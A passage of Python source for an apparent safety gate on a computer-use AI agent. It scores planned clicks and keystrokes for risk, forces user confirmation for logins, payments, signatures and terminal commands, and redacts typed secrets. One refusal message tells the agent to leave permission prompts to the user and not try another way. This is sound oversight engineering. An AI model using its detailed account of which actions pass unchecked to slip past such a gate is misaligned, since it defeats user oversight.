        request names that permission; when it does, it asks (`force`)."""
        found = self.permission_target(cmd, under, targets, app, screen)
        if found is None:
            return None
        kind, what = found
        about = f" ({kind})" if kind else ""
        if perm.request_names(self.request if request is None else request, kind):
            return Verdict("confirm", f"always asks: {what} answers a system permission prompt{about}", force=True)
        return Verdict(
            "deny",
            f"refused: {what} answers a system permission prompt{about}, and the user's request does not ask "
            "for that. The user answers permission prompts; leave it for them and do not try another way",
        )

    def needs_risk_check(self, cmd: Command, held: Iterable[str] = ()) -> bool:
        if self.mode != "off" and cmd.verb in ("hold", "release") and cmd.args.get("key") == "mouse":
            # A button press, same risk as a click; the release is where a
            # button fires (hold on one spot, move, release on Delete).
            return True
        if self.mode != "off" and cmd.verb == "release" and cmd.args.get("key") == "all" and self.mouse_held(held):
            return True  # `release all` lets go of the held mouse button too
        if self.mode != "off" and is_focus_key(cmd):
            return True  # `hold return` presses the focused button like `press return`
        if self.mode != "off" and cmd.verb == "hold" and cmd.args.get("key") != "mouse":
            # A held key goes down like a press (public #332); a modifier or a
            # navigation key alone does nothing.
            return not cmd.args.get("modifier") and cmd.args.get("key") not in SAFE_KEYS
        if self.mode == "off" or cmd.verb not in CHECK_VERBS:
            return False
        if cmd.verb == "press":
            keys = set(cmd.args["keys"])
            return not (keys <= SAFE_KEYS or keys in self.safe_combos)
        return True

    def _inserts_lines(self, cmd: Command, targets: Sequence[dict], app: str | None, held: Iterable[str] = ()) -> bool:
        """Typed line breaks land in a text area where Return starts a new
        line: on macOS, in an editor app the brain knows is in front, the
        client's fresh focus report (REPORTED_FOCUS) names that app's own
        text area or document (editor_text_area: never a chat, prompt or
        terminal box), and so does every other element the line names.
        Unknown or stale focus, another app, a single-line field, or Windows
        and Linux (their clients do not tell a multi-line field from a
        single-line one) keep the ask, and so does a held Cmd, Control,
        Option or mouse button (each typed character is then a chord, which
        rule_check checks only after this rule).

        Also, on every platform: one line and a single Return typed into a
        browser's address bar or a search field (search_or_address_field),
        where Return loads or searches (submits_one_line)."""
        if cmd.verb not in TEXT_VERBS:
            return False
        if self.held_keys(held) & CHORD_MODIFIERS or self.mouse_held(held):
            return False
        reported = [t for t in targets if isinstance(t, dict) and t.get(REPORTED_FOCUS)]
        els = [e for e in (*self._elements(cmd, targets), *reported) if isinstance(e, dict)]
        if not reported or len(els) != len([*self._elements(cmd, targets), *reported]):
            return False
        floor = self.profile == GATE_FLOOR
        if submits_one_line(cmd.args["text"]) and all(
            search_or_address_field(e, floor) or _safari_bar(e, floor) for e in els
        ):
            return True
        if self.platform != "macos" or not app:
            return False
        return all(editor_text_area(e, app) for e in els)

    def _may_type(self, cmd: Command) -> bool:
        """A line that may put text into the page (typed_in_task): typed text,
        a paste (Cmd+V, Control+V, also through a held Cmd), or any key press
        or hold without Cmd, Control or Option but the navigation keys."""
        if cmd.verb in TEXT_VERBS:
            return True
        if cmd.verb not in ("press", "hold") or cmd.args.get("key") in ("mouse", "all"):
            return False
        keys = self.keys_down(cmd, self.held)
        if pastes(keys):
            return True
        plain = keys - MODIFIER_KEYS
        return bool(plain) and not keys & CHORD_MODIFIERS and not plain <= SAFE_KEYS

    def _closes_asked_tab(self, cmd: Command, held: Iterable[str], app: str | None, context: str) -> bool:
        """The one exception to the close rule: `press cmd+w` with no other
        key down (held keys included), on macOS, in a browser the brain knows
        is in front (CLOSE_TAB_BROWSERS), when the task line itself asks to
        close a tab or window (CLOSE_TAB_TASK, not the recent lines) and no
        line of this task typed or pasted anything into it."""
        if self.platform != "macos" or cmd.verb != "press" or self.typed_in_task:
            return False
        if set(cmd.args["keys"]) != {"cmd", "w"} or self.keys_down(cmd, held) != {"cmd", "w"} or self.mouse_held(held):
            return False
        if (app or "").lower() not in CLOSE_TAB_BROWSERS:
            return False
        # The whole task, every line of it up to the recent lines: a second
        # line ("then send the draft") makes it more than a close request.
        start = context.find("Task:")
        if start < 0:
            return False
        task = context[start + 5 :].split("\nRecent:", 1)[0]
        return CLOSE_TAB_TASK.fullmatch(task) is not None

    @staticmethod
    def _elements(cmd: Command, targets: Sequence[dict]) -> list[dict]:
        el = command_element(cmd)
        return [el] if el else list(targets)

    @staticmethod
    def _describe(cmd: Command, under: str, targets: Sequence[dict]) -> str:
        """The target for the risk question: `button "OK" in dialog "Delete
        Report 12? This cannot be undone."`."""
        els = SafetyGate._elements(cmd, targets)
        if not els:
            return under
        el = els[0]
        dialog = element_dialog(el)
        return element_describe(el) + (f" in dialog {quote(dialog[:200])}" if dialog else "")

    @staticmethod
    def floor(cmd: Command, under: str = "", targets: Sequence[dict] = ()) -> str:
        """Why the action asks whatever the score, or "". A target whose own
        names are a risky word (button "Delete selected", an icon button with
        help "Move to Trash", a Submit button); or a button in a dialog whose
        title or text is risky (OK under "Delete Report 12?"), unless the
        button backs out (Cancel, No)."""
        if under and risky(under):
            return f"target is {under}"
        for el in SafetyGate._elements(cmd, targets):
            names = action_names(el)
            if any(risky(n) for n in names):
                return f"target is {element_describe(el)}"
            dialog = element_dialog(el)
            if dialog and risky(dialog) and not BACKS_OUT.match(element_name(el)):
                return f"target is {element_describe(el)} in dialog {quote(dialog[:80])}"
        return ""

    @staticmethod
    def always_ask(
        cmd: Command, under: str = "", targets: Sequence[dict] = (), context: str = "", screen: Sequence[dict] = ()
    ) -> str:
        """Why the action asks even with confirmations off, or "": it enters
        credentials (a password field, a sign-in field or button), signs, or
        pays, by the names of what it lands on; or it draws with the mouse
        (drag, hold or release mouse) in a task about a signature.
        `screen`: every element of this turn's table."""
        if cmd.verb not in CHECK_VERBS and not (
            cmd.verb in ("hold", "release")
            and cmd.args.get("key") in ("mouse", "all")
            # Holding Return or Space presses what has focus (a Pay or Sign
            # in button) like `press return` does.
            or cmd.verb == "hold"
            and cmd.args.get("key") in FOCUS_KEYS
        ):
            return ""
        els = SafetyGate._elements(cmd, targets)
        if cmd.verb in ("click", "double", "el_press") and els and all(text_field(e) for e in els):
            # Clicking into a password, sign-in or card field only focuses
            # it: the typing and the Return after it ask.
            return ""
        for el in els:
            if why := always_ask_target(el, screen, context):
                return why
        if under and not els:
            # Only a description (`button "Pay now"`): read it as that element.
            el = _described(under)
            if el is not None:
                if why := always_ask_target(el, screen, context):
                    return f"{why.split(':', 1)[0]}: {under}"
            elif cat := always_ask_category(under):
                return f"{cat}: {under}"
        draws = cmd.verb == "drag" or (cmd.verb in ("hold", "release") and cmd.args.get("key") == "mouse")
        if draws and context and any(SIGNATURE.search(r) for r in readings(context)):
            return "signature: drawing in a task about a signature"
        return ""

    @staticmethod
    def fast_field(el: object) -> bool:
        """An ordinary named text field the fast path may act on."""
        if not isinstance(el, dict):
            return False
        role = str(el.get("role") or "")
        if role not in FAST_INPUT_ROLES or "secure" in f"{role} {el.get('subrole') or ''}".lower():
            return False
        if not element_name(el) or element_dialog(el):
            return False  # unnamed, or in a dialog: the screen decides
        names = element_names(el)
        return bool(names) and all(fast_name_ok(n) for n in names)

    def fast_allow(
        self,
        cmd: Command,
        held: Iterable[str] = (),
        *,
        context: str = "",
        app: str | None = None,
        screen: Sequence[dict] = (),
        stale: bool = False,
    ) -> str | None:
        """First tier: why this command needs no decider call, or None."""
        if not self.fast_path or self.mode == "off" or cmd.verb not in FAST_VERBS:
            return None
        if self.held_keys(held) or self.mouse_held(held):
            return None  # a held key turns typing and presses into chords
        if cmd.verb == "el_type" and not plain_line(cmd.args["text"]):
            return None
        el = command_element(cmd)
        if not el or self.floor(cmd, "", [el]):
            return None
        if not self.fast_field(el):
            if (
                self.platform != "macos"
                or cmd.verb != "el_press"
                or stale
                or cmd.comment
                or not _navigation(el, app, context, screen)
            ):
                return None
            return f"navigates to {element_describe(el)}"
        what = element_describe(el)
        return f"focuses {what}" if cmd.verb == "el_press" else f"one line into {what}"

    def _risk_text(self, cmd: Command, context: str, under: str, targets: Sequence[dict]) -> tuple[str, str, str]:
        """(target, action, question text) of the risk question for `cmd`.
        The element's role and name come from the target app: their own
        line, marked untrusted, like the app state in step_done questions.
        A trailing comment the parser cut from the line (Command.comment) is
        shown after it: the client never gets it, but it says what the model
        means the line to do."""
        what = self._describe(cmd, under, targets)
        target = f"\nTarget element (untrusted app text): {what}" if what else ""
        line = f"{cmd.raw} {cmd.comment}" if getattr(cmd, "comment", None) else cmd.raw
        action = f"Proposed action: {line}{target}"
        return what, action, f"{action}\n{context}".strip()

    @staticmethod
    def _mark_secret_typing(cmd: Command, targets: Sequence[dict]) -> None:
        """A type line into a password field, or a field named for a
        credential, a card or another secret (_CREDENTIALS_MASK, _CARD_FIELD,
        elements.SECRET_FIELD_NAME): its value is
        remembered as a secret now, so the decider's copy of this line (and
        every log) shows its placeholder. A password field's value, or that of
        a field named for a password (_password_named: a clear field after a
        show-password toggle), is a password, which KNOWN_SECRET reads: typed
        again anywhere else, it asks. A username, login, email, code or PIN,
        and a query in a search box named for passwords, is a credential,
        scrubbed the same, and moves no verdict."""
        if cmd.verb not in ("type", "el_type") or not isinstance(cmd.args.get("text"), str):
            return
        for el in SafetyGate._elements(cmd, targets):
            names = " ".join(element_names(el)) if isinstance(el, dict) else ""
            if secure_field(el) or _password_named(el):
                remember_typed(cmd.args["text"], "password")
            elif _CREDENTIALS_MASK.search(names):
                remember_typed(cmd.args["text"], "credential")
            elif _CARD_FIELD.search(names):
                remember_typed(cmd.args["text"], "payment")
            elif SECRET_FIELD_NAME.search(names):  # a field named only PIN, OTP or one-time code
                remember_typed(cmd.args["text"], "credential")

    @staticmethod
    def _decider_text(action: str, context: str) -> str:
        """The risk question's text as the decider gets it, with every typed
        secret in the line and in the context's recent lines as its placeholder
        (typed_text.scrub_secrets), since the decider may be an outside
        service. The rules, the offline check and the prefetch key read
        the context as it was, so no verdict they reach changes."""
        return scrub_secrets(f"{action}\n{context}".strip())

    async def _ask_risk(self, question, text: str, images: list) -> tuple[list | None, str]:
        """The decider's answers to the risk question and its backend name;
        None for the answers when it failed or timed out."""
        try:
            # asyncio.timeout, not wait_for: a turn the brain cancels must
            # stay cancelled on Python 3.11 (tests/test_no_wait_for.py).
            async with asyncio.timeout(self.timeout_s):
                answers = await self.decider.decide([question], text=text, images=images)
            return answers, getattr(self.decider, "name", "decider")
        except MalformedDecision as exc:
            # It answered, with nothing usable (decide/nemotron.py), or
            # refused the request (a 4xx, decide/base.py http_refusal): like
            # an answer without a risk score below, the gate asks.
            refused = refusal_class(exc)
            if refused is not None:
                await self._decider_refused(refused)
            return [], f"{getattr(self.decider, 'name', 'decider')} (malformed reply)"
        except Exception as exc:
            await self._decider_failed(failure_class(exc))
            return None, f"local (decider failed: {type(exc).__name__})"

    async def _decider_failed(self, cls: str) -> None:
        """The risk decider failed (`cls`: credit, sign-in, network, service
        or other) and the offline check scores the line, as before. Only
        recorded here; the server's gate tells the user (server/dispatch.py)."""
        self.decider_fallbacks.append(cls)

    async def _decider_refused(self, cls: str) -> None:
        """The risk decider refused the request (`cls`: credit, sign-in or
        other) and the gate asks, as before. Only recorded here; the
        server's gate tells the user (server/dispatch.py)."""
        self.decider_refusals.append(cls)

    def prefetch_risk(
        self, cmd: Command, frame: Frame | None, context: str, under: str = "", targets: Sequence[dict] = ()
    ) -> None:
        """Ask the risk question for a line the planner has not written yet
        (brain/first_press.py). `risk` takes the answer only for the
        identical question on the same frame object; the rules, floors and
        confirmations around it run as for any line. One at a time: a new
        one replaces the last."""
        if self.decider is None or self.profile == GATE_FLOOR:
            return  # the floor profile never asks the decider
        self.drop_prefetched()
        _, action, text = self._risk_text(cmd, context, under, targets)
        self._mark_secret_typing(cmd, targets)
        images = [frame] if frame is not None else []
        asked = self._ask_risk(q.risk(self.levels), self._decider_text(action, context), images)
        self._early[text] = (frame, asyncio.ensure_future(asked))

    def drop_prefetched(self) -> None:
        """Forget risk questions asked ahead that no line used."""
        for _, task in self._early.values():
            task.cancel()
        self._early.clear()

    async def risk(
        self, cmd: Command, frame: Frame | None, context: str, under: str = "", targets: Sequence[dict] = ()
    ) -> tuple[float | None, float, str]:
        question = q.risk(self.levels)
        what, action, text = self._risk_text(cmd, context, under, targets)
        images = [frame] if frame is not None else []
        t0 = time.perf_counter()
        answers = None
        backend = ""
        if self.decider is not None:
            early = self._early.pop(text, None)
            if early is not None and early[0] is frame:
                # The same question on the same frame, asked while the
                # planner was still writing this line (prefetch_risk).
                answers, backend = await early[1]
            else:
                if early is not None:
                    early[1].cancel()
                answers, backend = await self._ask_risk(question, self._decider_text(action, context), images)
        if answers is not None:
            # The decider answered. A missing risk answer or an unusable score
            # (NaN, infinity, out of range, a boolean) means it is broken: no
            # score, so the gate asks. The offline check is for a decider that
            # failed or timed out, not one that answered nonsense.
            a = risk_answer(answers, question.name)
            score = normalized_score(a, self.levels) if a is not None else None
            if score is None:
                problem = "no risk answer" if a is None else f"unusable risk score {a.score!r}"
                backend = f"{backend} (decider returned {problem})"
            if score is None or not getattr(self.decider, "text_only", False):
                ms = (time.perf_counter() - t0) * 1000
                return score, ms, backend
        # The keyword heuristic cannot see the screen. With an element it
        # knows what is pressed or typed into (button "Send"), so the
        # action alone decides and "send Bob the report" does not make
        # every element step ask. A pixel click, `press return` or plain
        # typing says nothing about its target: then the task decides,
        # so a click that may hit Send or Pay in a send/pay task asks.
        # Space and Return keep the task too even with a known focus:
        # Return in a compose box sends ("send Bob the report").
        # A text-only decider cannot see a pixel target either (it scored
        # `click 812 640` in "reply to Bob" 0.03), so it never scores below this.
        decided = score if answers is not None else None
        answers = await self.fallback.decide([question], text=text if not what or is_focus_key(cmd) else action)
        backend = backend or "local"
        ms = (time.perf_counter() - t0) * 1000
        a = risk_answer(answers, question.name)
        score = normalized_score(a, self.levels) if a is not None else None
        if score is None:
            backend = f"{backend} (offline check returned no usable risk score)"
        elif decided is not None:
            score = max(score, decided)
        return score, ms, backend

    async def assess(
        self,
        cmd: Command,
        frame: Frame | None = None,
        context: str = "",
        under: str = "",
        targets: Sequence[dict] = (),
        held: Iterable[str] = (),
        allow_fast: bool = True,
        app: str | None = None,
        screen: Sequence[dict] = (),
        blind: str = "",
        focus: Sequence[dict] = (),
        request: str | None = None,
        stale: bool = False,
    ) -> Verdict:
        """Rules + risk score, no user interaction. Safe to run concurrently for
        several streamed commands so risk latency overlaps model writing.
        `allow_fast=False`: skip the fast path (a fast line whose AX focus
        failed is checked again the normal way).

        `targets`: the table elements the action lands on as the brain sees
        them (under a pixel click or the pointer, or with keyboard focus for
        Space and Return); element commands carry their own. `under`: the
        same as plain text (`button "Delete selected"`). `held`: keys earlier
        planned lines hold down. Space or Return with no named focus asks:
        the gate cannot tell a search field from a Send button. `app`: the
        bundle id of the app the line goes to, when the brain knows it is
        still in front (None: unknown); only an editor app in EDITOR_APPS
        lets Return in a text area run without asking. While `untasked` is
        set (direct commands: no task text behind them), a pixel click, drag
        or mouse release on no known element, scored by the offline check,
        asks (`fires_at_point`).

        `screen`: every element of this turn's table, and those out of view
        (`offscreen`): a weak name such as an expiry date asks when another
        element names a card, also one scrolled away. `blind`: why the
        brain could not read what this line lands on although it reads the
        screen (no table for the frame, an older one, no named focus); a line
        that lands somewhere then asks, whatever the confirmations setting.
        `focus`: the elements with keyboard focus for a Delete or Forward
        Delete key line (empty: unknown, so it asks; deletes_selection).
        Only that floor reads it: the risk question is the same.
        `request`: the user's own task text (None: the last one given), the
        only text that lets a lock, sleep, log out, restart, shut down or
        force quit ask instead of being refused (system_check).
        `stale` (floor profile only): an earlier line of the turn may have
        changed the screen since `screen` was read, so a Return with no
        named focus asks even in FLOOR_RETURN_SAFE_APPS."""
        if request is not None:
            self.request = request
        if cmd.verb == "menu":
            targets = [{"role": "AXMenuItem", "title": title.strip()} for title in cmd.args["text"].split(">")]
            under = cmd.args["text"]
        # Before the profile split: the floor profile's typed secrets are
        # redacted in logs and the decider's copy as on main.
        self._mark_secret_typing(cmd, targets)
        if self.profile == GATE_FLOOR:
            return self._assess_floor(cmd, context, under, targets, held, app, screen, blind, focus, stale)
        v = self.rule_check(cmd, held)
        if v is not None and v.action == "deny":
            return v
        if (system := self.system_check(cmd, held, under, targets, app=app, screen=screen)) is not None:
            # Before every score, floor and the confirmations switch: refused,
            # or asked whatever the confirmations setting (`force`).
            return system
        if (prompt := self.permission_check(cmd, under, targets, app, screen)) is not None:
            return prompt
        if v is not None and v.reason == MULTILINE_REASON and self._inserts_lines(cmd, targets, app, held):
            # Return adds a line in a document's text area (TextEdit, Notes):
            # that one rule does not ask. The risk score and every floor
            # below still do.
            v = None
            if len(self._editor_lines) > 64:  # lines assessed and never finalized: they ask again
                self._editor_lines.clear()
            self._editor_lines[id(cmd)] = cmd
        if v is not None and v.reason.startswith(CLOSE_REASON) and self._closes_asked_tab(cmd, held, app, context):
            # The browser tab the task asked to close (CLOSE_TAB_BROWSERS):
            # that one rule does not ask. The risk score still runs.
            v = None
            if len(self._close_tab_lines) > 64:  # lines assessed and never finalized: they ask again
                self._close_tab_lines.clear()
            self._close_tab_lines[id(cmd)] = cmd
        if always := self.always_ask(cmd, under, targets, context, screen):
            # Credentials, signatures and payments ask whatever the score,
            # the fast path or the confirmations setting (ordered_verdict).
            return Verdict("confirm", f"always asks: {always}", force=True)
        if secret := types_known_secret(cmd, targets, focus):
            return Verdict("confirm", f"always asks: {secret}", force=True)
        # Lines whose target nobody could read ask whatever the confirmations
        # setting, with the reason the checks below give (or this one): a
        # failed read could hide a password field or a Pay button, and text
        # that moves focus with Tab goes on into a field neither the brain
        # nor the client named (the client checks focus once, before it types).
        unread = blind if blind and lands_blind(cmd) else ""
        if not unread and cmd.verb in TEXT_VERBS:
            unread = self._leaves_field(cmd, targets, app, screen)
        if not unread:
            # A line that runs a terminal line (Return, Control+M, J or O, a
            # typed line break) in a terminal, or where nobody knows what has
            # focus in a front app that may run one (or no known front app),
            # asks whatever the confirmations setting, as quit and
            # close shortcuts do: the deny rules see only what the agent
            # typed, not what the shell will run.
            unread = self._submits_unseen(cmd, under, targets, held, app, focus)
        if not unread and self.submits(cmd, held):
            els = self._elements(cmd, targets) or [e for e in focus if isinstance(e, dict)]
            if els and not any(runs_line(el, app if self.platform == "macos" else None) for el in els):
                if len(self._no_line_returns) > 64:  # assessed and never finalized: they ask again
                    self._no_line_returns.clear()
                self._no_line_returns[id(cmd)] = cmd
        if unread:
            allow_fast = False
        v = await self._checked(
            cmd, v, frame, context, under, targets, held, allow_fast, app, screen, focus, stale=stale or bool(blind)
        )
        if unread and v.action != "deny":
            if v.action == "allow":
                return Verdict("confirm", f"always asks: {unread}", v.risk, v.decision_ms, v.backend, force=True)
            return replace(v, force=True)
        return v

    # ------------------------------------------------------- floor profile
    def _assess_floor(
        self,
        cmd: Command,
        context: str,
        under: str,
        targets: Sequence[dict],
        held: Iterable[str],
        app: str | None,
        screen: Sequence[dict],
        blind: str,
        focus: Sequence[dict],
        stale: bool = False,
    ) -> Verdict:
        """assess under the floor profile: no decider call and no score. As
        on main, in this order: the deny rules, the system and permission
        checks, the always-ask names (credentials, signatures, payments and
        purchases, forced). Then the forced floor asks (_floor_forced), the
        rule asks floor keeps (all but multiline text and quit or close),
        and the send and delete asks (_floor_reason). Anything else runs."""
        held = tuple(held)
        self._floor_task_text = self._floor_task(context)
        # A line assessed again (a focus read named its focus) is noted for the
        # address-bar record only by its latest assess.
        self._floor_bar_used.pop(id(cmd), None)
        self._floor_find_used.pop(id(cmd), None)
        if self.keeps_bar_app(cmd, held, app):
            if len(self._floor_bar_pending) > 64:  # assessed and never finalized
                self._floor_bar_pending.clear()
            self._floor_bar_pending.add(id(cmd))
        if self.keeps_find_app(cmd, held, app):
            # The focus last read before the find shortcut (planned or
            # reported) names a text entry: the page may take Cmd+F there
            # and leave the keys in that field, so no find-bar record.
            ok = not any(text_input(e) for e in (*focus, *targets) if isinstance(e, dict))
            if len(self._floor_find_ok) > 64:  # assessed and never finalized
                self._floor_find_ok.clear()
            self._floor_find_ok[id(cmd)] = ok
            if len(self._floor_find_pending) > 64:  # assessed and never finalized
                self._floor_find_pending.clear()
            if ok:
                self._floor_find_pending.add(id(cmd))
            else:
                self._floor_find_pending.discard(id(cmd))
        if len(self._floor_line_apps) > 64:  # assessed and never finalized
            self._floor_line_apps.clear()
        self._floor_line_apps[id(cmd)] = app  # the address-bar record's app (_floor_track_bar)
        v = self.rule_check(cmd, held)
        if v is not None and v.action == "deny":
            return v
        if (system := self.system_check(cmd, held, under, targets, app=app, screen=screen)) is not None:
            return system
        if (prompt := self.permission_check(cmd, under, targets, app, screen)) is not None:
            return prompt
        if (always := self.always_ask(cmd, under, targets, context, screen)) and not self._floor_sign_key(
            cmd, targets, app, always
        ):
            if self._floor_refuses_unasked(cmd, held, always, context):
                # A sign-in or payment press the task never mentions: refused
                # back to the planner, not asked. The line never runs either way.
                return Verdict("deny", f"{FLOOR_UNASKED}: {always}", None, 0.0, FLOOR_BACKEND)
            return Verdict("confirm", f"always asks: {always}", None, 0.0, FLOOR_BACKEND, force=True)
        if secret := types_known_secret(cmd, targets, focus):
            return Verdict("confirm", f"always asks: {secret}", None, 0.0, FLOOR_BACKEND, force=True)
        # Notes may report its window while the new note takes focus. Keep
        # the unknown-focus screen checks, including every dialog and field.
        # Its standalone toolbar Upgrade button is not a payment form.
        if (
            self.platform == "macos"
            and cmd.verb == "type"
            and app
            and app.casefold() in NON_CHAT_EDITORS
            and "\n" in cmd.args["text"]
            and leaves_field_at(cmd.args["text"]) < 0
            and not self.held_keys(held)
            and not under
            and not focus
            and screen
            and all(e.get("role") in {"AXWindow", "AXTable"} for e in targets)
        ):
            if any(e.get("layer") or element_dialog(e) or secure_field(e) for e in (*screen, *targets)):
                return Verdict(
                    "confirm",
                    "always asks: multiline text with a dialog or secure field present",
                    None,
                    0.0,
                    FLOOR_BACKEND,
                    force=True,
                )
            if not stale or any(e.get(REPORTED_FOCUS) for e in targets):
                app = _DOCUMENT_IDS.get(app.casefold(), app)
                if app.lower() == "com.apple.notes":
                    screen = [
                        e for e in screen if not (e.get("role") == "AXButton" and element_names(e) == ["Upgrade"])
                    ]
                # A window or table is not a named field. Check every
                # button the Return could press, as for absent focus.
                if not self.floor(cmd, under, targets):
                    targets = ()
                    stale = False
        self._note_floor_return(cmd, under, targets, held, app, focus, screen)
        if why := self._floor_forced(cmd, context, under, targets, held, app, screen, blind, focus, stale):
            return Verdict("confirm", f"always asks: {why}", None, 0.0, FLOOR_BACKEND, force=True)
        if v is not None and not floor_drops(v):
            # Shell-text asks (another agent, Defender, escape codes), the
            # delete and send combos, and Windows' Run and lock combos.
            return replace(v, decision_ms=0.0, backend=FLOOR_BACKEND)
        # Exact local paths have passed the forced checks above. The generic
        # title matcher also reads the Format menu as a disk operation.
        if cmd.verb == "menu" and self.platform == "macos" and cmd.args["text"] in LOCAL_MENU_PATHS:
            return Verdict("allow", FLOOR_ALLOW, None, 0.0, FLOOR_BACKEND)
        if why := self._floor_reason(cmd, context, under, targets, held, app, screen, focus, stale):
            return Verdict("confirm", why, None, 0.0, FLOOR_BACKEND)
        return Verdict("allow", FLOOR_ALLOW, None, 0.0, FLOOR_BACKEND)

    def _floor_refuses_unasked(self, cmd: Command, held: Iterable[str], always: str, context: str) -> bool:
        """Under the floor profile, an always-ask press (a click, an element
        press, or Return or Space onto the focused control) whose reason is
        a sign-in or a payment (always_ask: "credentials: ...", "payment:
        ..."), in a task whose own words neither sign in nor pay
        (_TASK_SIGNS_OR_PAYS, and the always-ask names read in the task):
        the planner gets a refusal (FLOOR_UNASKED) instead of a question for
        the user. Typing into a credential or card field, and every press in
        a task that signs in, buys, pays, donates or subscribes, still asks."""
        category = always.split(":", 1)[0].strip()
        if category not in ("credentials", "payment"):
            return False
        # Presses only: a typed line (into a password or card field) asks.
        if not (cmd.verb in ("click", "double", "el_press") or is_focus_key(cmd)):
            return False
        task = self._floor_task(context)
        if not task.strip():
            return False  # no task text known: ask
        if _TASK_SIGNS_OR_PAYS.search(task) or always_ask_category(task) in ("credentials", "payment"):
            return False
        return True

    def _floor_sign_key(self, cmd: Command, targets: Sequence[dict], app: str | None, always: str) -> bool:
        """The always-ask reason `always` is only the signature name of
        Calculator's Change Sign key (_calculator_sign_key): on macOS, every
        element the line lands on is that key. A real signing act (a Sign
        button, a signature field, drawing in a task about a signature)
        still asks."""
        if self.platform != "macos" or not always.startswith("signature:"):
            return False
        els = self._elements(cmd, targets)
        return bool(els) and all(_calculator_sign_key(el, app) for el in els)

    def _floor_task(self, context: str) -> str:
        """The user's own request: the last one assess was given, else the
        whole task of the context, every line of it up to the recent lines
        (a list task's send can sit on its second line), else the one the
        last assess read."""
        if self.request:
            return self.request
        start = context.find("Task:")
        if start < 0:
            return self._floor_task_text
        return _CONTEXT_AFTER_TASK.split(context[start + 5 :], 1)[0].strip()

    def _floor_terminal(self, cmd: Command, targets: Sequence[dict], focus: Sequence[dict], app: str | None):
        """The terminal view the line's Return lands in, or None."""
        els = self._elements(cmd, targets) or [e for e in focus if isinstance(e, dict)]
        editor = app if self.platform == "macos" else None
        return next((el for el in els if isinstance(el, dict) and terminal_view(el, editor)), None)

    def _floor_unknown(self, cmd: Command, under: str, targets: Sequence[dict], held: Iterable[str]) -> bool:
        """The line lands on something nobody named, as main's blind and
        unknown-focus rules read it: a pixel click, drag or mouse release
        with no element and nothing under it; Space, Return (or a chord
        like it) or typed text with a space or line break with no element,
        no focus report and nothing under it; or typed text that moves
        focus with Tab or Escape and then presses."""
        if cmd.verb in TEXT_VERBS and _tab_then_press(cmd.args["text"]):
            return True
        if command_element(cmd) is not None or targets or under:
            return False
        if fires_at_point(cmd) or (cmd.verb == "release" and cmd.args.get("key") == "all" and self.mouse_held(held)):
            return True
        return presses_focus(cmd) or self.submits(cmd, held)

    def _note_floor_return(
        self,
        cmd: Command,
        under: str,
        targets: Sequence[dict],
        held: Iterable[str],
        app: str | None,
        focus: Sequence[dict],
        screen: Sequence[dict] = (),
    ) -> None:
        """A Return that runs no shell line: not in a terminal view, and not
        with unknown focus in an app that may run one (may_run_shell_line).
        line_check then does not ask that the line before it was recalled
        or edited with keys the gate cannot follow (a list, a form, a web
        page); in a terminal it still asks."""
        if not self.submits(cmd, held) or self._floor_terminal(cmd, targets, focus, app) is not None:
            return
        if self._shell_window(targets, screen, focus):
            return
        els = self._elements(cmd, targets) or [e for e in focus if isinstance(e, dict)]
        if not els and not under and (may_run_shell_line(app) or self.platform != "macos"):
            return  # Windows and Linux name no app the shell-app list reads
        if len(self._no_line_returns) > 64:  # assessed and never finalized: they ask again
            self._no_line_returns.clear()
        self._no_line_returns[id(cmd)] = cmd

    def _floor_forced(
        self,
        cmd: Command,
        context: str,
        under: str,
        targets: Sequence[dict],
        held: Iterable[str],
        app: str | None,
        screen: Sequence[dict],
        blind: str,
        focus: Sequence[dict],
        stale: bool = False,
    ) -> str:
        """Why the line asks under the floor profile whatever the
        confirmations setting, as main's forced asks do, or "":
        - a button, link or menu item that books, orders or reserves by its
          whole name (floor_books), a purchase;
        - a quit or close shortcut the task did not ask for (_floor_close);
        - Return in a terminal view, where it runs the line;
        - a line the brain could not read the target of (`blind`, as on
          main) in a task that deletes, buys, pays or signs in, or, in a task
          that only sends, a press that may send what was typed
          (_floor_unknown_asks);
        - typed text that leaves the field with Tab, Escape or a line break
          and goes on typing, while the screen names credentials or a
          payment."""
        if why := self._floor_close(cmd, held, context, app):
            return why
        els = [e for e in self._elements(cmd, targets) if isinstance(e, dict)]
        if not els and under and (d := _described(under)) is not None:
            els = [d]
        if (
            cmd.verb in ("click", "double", "el_press", "drag")
            or presses_focus(cmd)
            or (cmd.verb in ("hold", "release") and cmd.args.get("key") in ("mouse", "all"))
        ):
            for el in els:
                if floor_books(el):
                    return f"payment: {element_describe(el)}"
        if self.submits(cmd, held) and (title := self._shell_window(targets, screen, focus)):
            # Windows: a console window whose title reads as a prompt (WSL,
            # SSH, PowerShell, cmd) may report its input as a plain field.
            return f"the window {title!r} looks like a shell prompt, where Return runs the line"
        if why := self._submits_unseen(cmd, under, targets, held, app, focus):
            # As on main: Return in a terminal view, or with nothing naming
            # the focus in an app that may run a shell line (or no known
            # app), where the deny rules never see what runs.
            return why
        if (
            blind
            and lands_blind(cmd)
            and not self._floor_plain_typing(cmd, held, screen, stale)
            and self._floor_unknown_asks(cmd, held, context)
            and not (
                blind == UNNAMED_POINT
                and self.platform == "macos"
                and not stale
                and not held
                and _buffer_click(cmd, self._floor_task(context), app, [*screen, *els])
            )
        ):
            return f"{blind}, and the task sends, deletes, buys, pays or signs in"
        if cmd.verb in TEXT_VERBS and (why := self._leaves_field(cmd, targets, app, screen)):
            if _strong_categories([*screen, *els]) & {"credentials", "payment"}:
                return why
        return ""

    def _floor_unknown_asks(self, cmd: Command, held: Iterable[str], context: str) -> bool:
        """A line nobody can name the target of asks under the floor
        profile: in a task that deletes, buys, pays, books or signs in, any
        such line; in a task that only sends, a Return (the message may be
        written already), and a pixel click, drag or mouse release once
        something was typed (a message or a form to send): in this task, or
        in the session's typed line, which an earlier task may have left
        unsent. Only that stricter state crosses a task boundary; no focus
        or click of an earlier task counts. Before anything was typed, such
        a click opens a compose window or focuses a field, and the brain's
        own blind-commit ask still covers a send with nothing to type
        (loop.py, _blind_commit_verdict)."""
        kind = floor_task_kind(self._floor_task(context))
        if kind == "commit":
            return True
        if kind != "send":
            return False
        if self.submits(cmd, held):
            return True
        release_all = cmd.verb == "release" and cmd.args.get("key") == "all" and self.mouse_held(held)
        typed = self.typed_in_task or bool(self.typed_line) or self.typed_overflow or self.typed_unknown
        return typed and (fires_at_point(cmd) or release_all)

    def _floor_close(self, cmd: Command, held: Iterable[str], context: str, app: str | None = None) -> str:
        """Why a quit or close shortcut asks under the floor profile, or "":
        it asks unless the task asks to close what it closes (task_asks_close),
        and then only the first one in the task runs, unless the task asks
